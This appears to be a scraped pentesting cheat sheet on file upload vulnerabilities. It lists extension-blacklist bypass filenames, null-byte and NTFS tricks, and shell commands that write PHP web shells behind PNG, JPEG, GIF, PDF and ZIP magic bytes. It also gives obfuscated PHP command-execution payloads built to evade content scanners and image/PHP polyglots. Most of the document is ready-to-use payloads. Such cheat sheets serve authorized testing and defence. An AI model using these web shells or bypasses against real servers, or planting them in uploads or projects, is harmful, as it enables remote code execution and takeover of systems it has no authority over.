# Hackviser - File Upload Vulnerabilities Attack Guide
Source: https://hackviser.com/tactics/pentesting/web/file-upload
Scraped: 2026-11-29 (from search excerpt)

## Detection / methodology
Find upload endpoints (`<input type="file">`). Test legit files, then malicious extensions: `.php .phtml .php3 .php4 .php5 .phps .pht .phar`. Observe responses (uploaded = vulnerable; blocked = try bypass). Burp Intruder on `filename` with an extension wordlist; Nuclei `file/` templates; Fuxploider.

## Extension blacklist bypass
- Case: `shell.PHP`, `shell.PhP`, `shell.pHP`.
- Alt extensions: `.php3 .php4 .php5 .php7 .phtml .pht .phps .phar .pgif .inc`.
- Double extensions: `shell.php.jpg`, `shell.jpg.php`, `shell.php.png`.
- Null byte (old): `shell.php%00.jpg`, `shell.php\x00.jpg`.
- Special chars: `shell.php::$DATA` (NTFS ADS), `shell.php .` (trailing dot), `shell.php ` (trailing space - Windows), `shell.php..jpg`, `shell..php`.

## Magic bytes bypass (prepend signature + payload)
```
echo -e '\x89\x50\x4E\x47\x0D\x0A\x1A\x0A<?php system($_GET["cmd"]); ?>' > shell.php   # PNG
printf '\xFF\xD8\xFF\xE0<?php system($_GET["cmd"]); ?>' > shell.php                     # JPEG
echo 'GIF89a<?php system($_GET["cmd"]); ?>' > shell.php                                 # GIF
echo '%PDF-1.5<?php system($_GET["cmd"]); ?>' > shell.php                               # PDF
printf '\x50\x4B\x03\x04<?php system($_GET["cmd"]); ?>' > shell.php                     # ZIP
```

## Content-filter bypass (obfuscated PHP, for content scanners)
```
<?=`$_GET[0]`?>                                   # short tag + backticks
<?php $a=$_GET;$b=$a['cmd'];system($b);?>         # variable indirection
<?php eval(base64_decode('c3lzdGVtKCRfR0VUWydjbWQnXSk7')); ?>   # base64
<?php $f='sy'.'stem';$f($_GET['cmd']); ?>         # string concat
<?php $a="\x73\x79\x73\x74\x65\x6d";$a($_GET['cmd']); ?>  # hex
<?php assert($_GET['cmd']); ?>                    # assert (PHP<7.2)
<?php $f=create_function('$c','return system($c);');$f($_GET['cmd']); ?>
```

## Polyglot files (valid image + executes as PHP)
```
echo 'GIF89a<?php system($_GET["cmd"]); __halt_compiler();?>' > poly.php
printf '\xFF\xD8\xFF\xE0\x00\x10JFIF\x00<?php system($_GET["cmd"]); ?>' > poly.php
# ZIP/PHP (JAR): cat stub.php archive.zip > polyglot.php (stub has __HALT_COMPILER())
```

## Attack vectors
Web shell RCE; XXE via file upload; stored XSS (SVG/HTML); SSRF.
